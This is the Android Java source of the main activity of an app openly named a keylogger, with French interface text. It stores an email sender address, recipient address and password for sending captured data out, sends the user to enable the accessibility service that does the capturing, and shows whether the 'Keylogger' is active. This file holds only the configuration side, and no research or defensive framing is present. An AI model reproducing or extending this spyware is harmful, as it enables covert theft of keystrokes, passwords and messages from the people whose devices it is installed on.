package com.klsservices.keylogger;

import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.provider.Settings;
import android.text.TextUtils;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import java.util.List;

public class MainActivity extends AppCompatActivity {

    private EditText etEmailFrom, etEmailTo, etPassword;
    private Button btnSave, btnOpenAccessibility;
    private TextView tvStatus;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        etEmailFrom = findViewById(R.id.et_email_from);
        etEmailTo = findViewById(R.id.et_email_to);
        etPassword = findViewById(R.id.et_password);
        btnSave = findViewById(R.id.btn_save);
        btnOpenAccessibility = findViewById(R.id.btn_accessibility);
        tvStatus = findViewById(R.id.tv_status);

        loadSettings();

        btnSave.setOnClickListener(v -> saveSettings());
        btnOpenAccessibility.setOnClickListener(v -> openAccessibilitySettings());
    }

    @Override
    protected void onResume() {
        super.onResume();
        updateStatus();
    }

    private void loadSettings() {
        android.content.SharedPreferences prefs = getSharedPreferences("kl_settings", MODE_PRIVATE);
        etEmailFrom.setText(prefs.getString("email_from", ""));
        etEmailTo.setText(prefs.getString("email_to", ""));
        etPassword.setText(prefs.getString("email_password", ""));
    }

    private void saveSettings() {
        String from = etEmailFrom.getText().toString().trim();
        String to = etEmailTo.getText().toString().trim();
        String password = etPassword.getText().toString().trim();

        if (TextUtils.isEmpty(from) || TextUtils.isEmpty(to) || TextUtils.isEmpty(password)) {
            Toast.makeText(this, "Remplissez tous les champs", Toast.LENGTH_SHORT).show();
            return;
        }

        android.content.SharedPreferences prefs = getSharedPreferences("kl_settings", MODE_PRIVATE);
        prefs.edit()
                .putString("email_from", from)
                .putString("email_to", to)
                .putString("email_password", password)
                .apply();

        Toast.makeText(this, "Paramètres sauvegardés ✓", Toast.LENGTH_SHORT).show();
    }

    private void openAccessibilitySettings() {
        startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
    }

    private void updateStatus() {
        android.view.accessibility.AccessibilityManager am = 
            (android.view.accessibility.AccessibilityManager) getSystemService(Context.ACCESSIBILITY_SERVICE);
        boolean isAccessibilityEnabled = false;

        List<AccessibilityServiceInfo> enabledServices = 
            am.getEnabledAccessibilityServiceList(
                AccessibilityServiceInfo.FEEDBACK_GENERIC);

        for (AccessibilityServiceInfo service : enabledServices) {
            if (service.getResolveInfo() != null && 
                service.getResolveInfo().serviceInfo != null &&
                service.getResolveInfo().serviceInfo.packageName 
                    .equals("com.klsservices.keylogger")) {
                isAccessibilityEnabled = true;
                break;
            }
        }

        tvStatus.setText(isAccessibilityEnabled ? 
            "✅ Keylogger ACTIF" : 
            "❌ Keylogger INACTIF - Activez le service d'accessibilité");
    }
}